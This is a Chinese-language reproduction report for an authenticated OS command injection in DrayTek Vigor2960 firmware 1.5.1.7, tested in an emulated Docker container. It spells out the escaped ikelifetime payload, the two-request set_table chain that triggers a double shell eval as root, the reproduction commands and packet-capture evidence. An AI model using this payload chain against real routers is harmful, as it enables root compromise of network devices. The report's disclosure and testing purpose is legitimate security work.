# VULN-ipsecpolicy1339-eval —— DrayTek Vigor2960 1.5.1.7 两请求链：`set_table` 未过滤选项值进入 `/etc/init.d/ipsec_policy` 行 1339 的 `eval $new_whack_str`（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`/etc/version` = `Vigor2960 / 1.5.1.7_Beta / 1.0`），本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=set_table`（handler 0x26aa0，会话门 level > 3）把 `options[].value` **零过滤**写进 UCI 后跑 `/bin/config_apply <config>`；两条请求链：
  1. `set_table add ipsec_policy.<name>`（sectiontype `ipsec-rule`）→ `/etc/init.d/ipsec_policy apply()` → `tunnel_add()`：行 259 先做一次 `eval \`uci show ... | eval sed ...\``（值被 shell 解析一次），约 19 个选项门后在行 873 把 whack 命令写入 `/tmp/booting_ipsec_policy`，其中 `--ikelifetime $ikelifetime` 未加引号
  2. `set_table modify network.wan1 {proto=none, proto6=disable}` → `/etc/init.d/network apply` → `ifup wan1` → `/lib/network/config.sh:778` `hotplug-call iface wan1 up` → `/etc/hotplug.d/iface/20-ipsec_policy` → `wan_changed()`：行 1299 从 `/tmp/booting_ipsec_policy` grep 出 whack 行，行 1339 `eval $new_whack_str` 再解析一次
- 触发机理（双重 eval）：payload 用**单层反斜杠转义**写在 `ikelifetime` 里（`30\;id\>\>/tmp/w5_ev1339\;\#`）。行 259 第一次 eval 时元字符被转义成字面量（不生效），写进 whack 行后变成未转义的 `--ikelifetime 30;id>>/tmp/w5_ev1339;#`；行 1339 第二次 eval 时 `;` 断句、`#` 注释掉 `--ipseclife ...`，`id>>/tmp/w5_ev1339` 以 root 执行
- 可观察现象（对照 → 触发）：
  - 请求 1（add w5tun1）后：`status 0`，`/tmp/booting_ipsec_policy` 的 whack 行含 `--ikelifetime 30;id>>/tmp/w5_ev1339;#`，但 `/tmp/w5_ev1339` 尚不存在
  - 请求 2（modify network.wan1）后：HTTP 200（`status -25`，仿真 /proc/uptime 噪声），`/tmp/w5_ev1339` 出现 = 24 字节 `uid=0(root) gid=0(root)`
  - 对照（同一 payload 放进 `description` 字段，不在 whack 行里）：whack 行为 `--ikelifetime 30 --ipseclife ...`，`/tmp/w5_ev_ctl_desc` 始终不存在
  - 对照（删掉 `/tmp/run/pluto/pluto.pid` 这个 hotplug 门）：add 成功但 hotplug 门不通过，`/tmp/w5_ev_ctl2` 不存在
  - 上下文：不带会话的 modify network 请求 → `status -10`
- 证据（本目录）：
  - `evidence/VULN-ipsecpolicy1339-eval.pcap` —— 143 帧真实 dumpcap 抓包（sha256 `49baf1f6716598e109b766d5096bc976172c83830326e5f33c6f78186a1616a2`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-ipsecpolicy1339-eval.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`（耗时约 80s，nonce `RV-e36ef1ded904e06fd77dd4e6`）

## 2. 前置条件与边界

- 需要**管理员会话**（level 7）；`set_table` 的会话门是 level > 3（operator level 4 依 round-10 证据同样过门，本次未用 operator 会话动态复测）
- 实验环境预置（PoC 通过 `docker exec` 幂等准备，非攻击面）：
  - `/tmp/run/pluto/pluto.pid` 两字节 stub：`/etc/hotplug.d/iface/20-ipsec_policy` 行 5 的门 `[ -f /tmp/run/pluto/pluto.pid ]`。真机上 IPsec 服务启用时 pluto 常驻，该文件自然存在
  - `/tmp/web_apply_lock` 目录存在，且每次 network apply 前 `rm -rf /tmp/web_apply_lock/network`（真机由 `/etc/init.d/boot` 创建；仿真缺 `/proc/uptime`，apply 在删锁之前中止）
  - PoC 开始时删除上次运行的测试 section `w5tun1/w5ctl1/w5ctl2`，保证可重复
- 响应中的 `status -25` 来自仿真缺 `/proc/uptime` 时 `/bin/config_apply` 的算术报错，属环境噪声（对照/触发同码）
- 未启动真实 pluto / IPsec 守护进程，未触发 `/etc/init.d/ssltunnel`、`/etc/init.d/acc_ctrl`
- 只在 Docker + qemu-user 固件仿真验证，未上真机

## 3. 复现环境

- 固件：`Vigor2960_v1.5.1.7.zip` 内 `V2960_1517.all`；UBIFS rootfs 解包到镜像 `/fw`
- 架构：ARM 32-bit EABI4 LSB（glibc 2.7）；容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 draytek-vigor2960:1.5.1.7`；本次验证实例是容器 `vigor2960-rv5`（宿主 18125→容器 80）
- 容器状态：`/fw/etc/persistence/config/ipsec_policy` 出厂为 0 字节；测试用的隧道 section 只存在于本次一次性容器，验证后容器删除

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
bash "$KIT/scripts/preflight.sh" --profile repro
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
     "$PROJ/poc/vuln-ipsecpolicy1339-eval.py" --target http://127.0.0.1:18096 \
     --cve VULN-ipsecpolicy1339-eval --project "$PROJ" \
     --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

本次生成上述 PCAP 时实际用的容器是 `vigor2960-rv5`、宿主端口 18125（抓包 filter `tcp port 18125`，见 `evidence/MAP.tsv`）；换端口时把 `--target` 与 `--capture-port` 同步改掉即可。

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-ipsecpolicy1339-eval.py --target http://127.0.0.1:18096`
（`REPRO_NONCE` 由 `repro-verify.sh` 注入，PoC 把它放进每个请求的 `X-Repro-Nonce` 头；容器名用 `--container` 或环境变量 `VIGOR_CONTAINER` 指定）

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-ipsecpolicy1339-eval.pcap`，143 帧，27820 字节，sha256 `49baf1f6716598e109b766d5096bc976172c83830326e5f33c6f78186a1616a2`
- 本次运行 nonce：`RV-e36ef1ded904e06fd77dd4e6`（见 `MANIFEST.json`；PCAP 原始字节里可检索到 9 次，证明抓包来自本次 PoC 运行）
- 登记时间（`MANIFEST.json` 的 `verified_at`，finalize 回填）：`2026-12-22T04:13:34Z`
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18125`，started_at=`2026-12-22T04:03:50Z`，stopped_at=`2026-12-22T04:05:10Z`，tag=`rv-VULN-ipsecpolicy1339-eval-1797912230-2459835`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-e36ef1ded904e06fd77dd4e6`
- 逐流摘要（`tshark -r ... -Y 'http.request'`，共 9 个 POST / 9 个 200 响应）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code` | 12 | 200 |
| 22 | `action=login`（admin/admin base64） | 26 | 200，`admin` + `Set-Cookie: SESSION_ID_VIGOR` |
| 36 | `action=set_table` modify network/wan1 {proto=none,proto6=disable}，**无**会话（上下文） | 42 | 200，`status -10` |
| 52 | `action=set_table` **add** ipsec_policy `w5tun1`（22 个 option，`ikelifetime=30\;id\>\>/tmp/w5_ev1339\;\#`） | 58 | 200，`status 0` |
| 69 | `action=set_table` modify network/wan1（触发 hotplug） | 75 | 200，`status -25`，容器 `/tmp/w5_ev1339` 出现 |
| 85 | `action=set_table` add ipsec_policy `w5ctl1`（`ikelifetime=30`，payload 放 `description`）（对照） | 91 | 200，`status 0` |
| 101 | modify network/wan1（对照的 hotplug） | 107 | 200，`status -25`，`/tmp/w5_ev_ctl_desc` 不存在 |
| 117 | `action=set_table` add ipsec_policy `w5ctl2`（payload 在 ikelifetime，但 pluto.pid 已删）（对照） | 123 | 200，`status 0` |
| 133 | modify network/wan1（对照，hotplug 门挡住） | 139 | 200，`status -25`，`/tmp/w5_ev_ctl2` 不存在 |

### 5.2 关键响应 / 日志

- 请求 1 之后（`/tmp/booting_ipsec_policy` 的 whack 行，截断）：
  `/usr/sbin/ipsec whack --name "w5tun1" --asynchronous --encrypt --ike aes128-sha1-modp1024 --esp aes256-sha1 ... --ikelifetime 30;id>>/tmp/w5_ev1339;# --ipseclife 28800 ... --listen`
  `chroot /fw /sbin/uci get ipsec_policy.w5tun1.ikelifetime` 回显 `30\;id\>\>/tmp/w5_ev1339\;\#`（UCI 里是转义形式，whack 行里未转义）
- 请求 2 之后：`docker exec vigor2960-rv5 cat /fw/tmp/w5_ev1339` → `uid=0(root) gid=0(root)`（24 字节）
- 对照（description）：whack 行为 `--ikelifetime 30 --ipseclife 28800 ...`，`/tmp/w5_ev_ctl_desc` 不存在
- 对照（pluto.pid 删除）：`/tmp/w5_ev_ctl2` 不存在（hotplug 门 20-ipsec_policy:5 拦住）
- 健康：lighttpd 存活，容器 `signal 11` 计数保持 6（与运行前一致，无新增崩溃）
- PoC 每次请求都带 `X-Repro-Nonce: RV-e36ef1ded904e06fd77dd4e6`，该值可在 PCAP 原始字节中检索到

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 返回 `admin` + Cookie | 200 `admin`，带 `SESSION_ID_VIGOR` |
| 上下文 | modify network 无 Cookie | 门拒绝 | 200 `status -10` |
| 请求 1 | add ipsec_policy w5tun1，`ikelifetime` 带转义 payload | whack 行含未转义 payload；marker 尚未出现 | `status 0`，whack 行含 `--ikelifetime 30;id>>/tmp/w5_ev1339;#`，无 marker |
| 请求 2 | modify network.wan1 {proto=none,proto6=disable} | hotplug → 行 1339 eval → marker | 200 `status -25`，`/tmp/w5_ev1339` = `uid=0(root) gid=0(root)` |
| 对照 | payload 放 description | 不在 whack 行 → 无 marker | whack 行 `--ikelifetime 30`，无 `/tmp/w5_ev_ctl_desc` |
| 对照 | pluto.pid 删除 | hotplug 门拦住 → 无 marker | add `status 0`，modify `status -25`，无 `/tmp/w5_ev_ctl2` |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`）验证，未上真机；未验证 WAN 侧暴露
- 两个环境预置（pluto.pid stub、web_apply_lock 目录与清锁）见 §2；`status -25` 属仿真噪声
- 仅管理员（level 7）会话动态复测；operator（level 4）过 level>3 门的推论来自 round-10 证据，本次未复测
- 未启动真实 pluto / IPsec 守护进程；未触发 `/etc/init.d/ssltunnel`、`/etc/init.d/acc_ctrl`、`/etc/init.d/ipsec_policy start`
- 注入只执行 `id` 重定向到 marker；未做持久化或其它利用
- 与 round-9 `VULN-ipsecpolicy-ucishow-eval`（同行 259/261/999 的单请求路径）是不同 sink/不同链，本报告只覆盖行 1339 两请求链
- 本报告引用的 hunt 阶段证据（无 PCAP）在 `../draytek_vigor2960_1.5.1.7_hunt11/hunt/findings/VULN-ipsecpolicy1339-eval.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` `set_table` 0x26aa0（门 0x26ae0）、apply helper 0x17f2c；`/bin/config_apply`；`/etc/apply_mapping`；`/etc/init.d/ipsec_policy` 行 255-943（`tunnel_add`，259，872-873）、1216-1224（`ucifile`）、1226-1374（`wan_changed`，1299，1338，1339）；`/etc/hotplug.d/iface/20-ipsec_policy` 行 5/14/33；`/sbin/hotplug-call` 行 49；`/lib/network/config.sh` 行 768-779（778）；`/etc/init.d/network` 行 711-718/857/866
- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
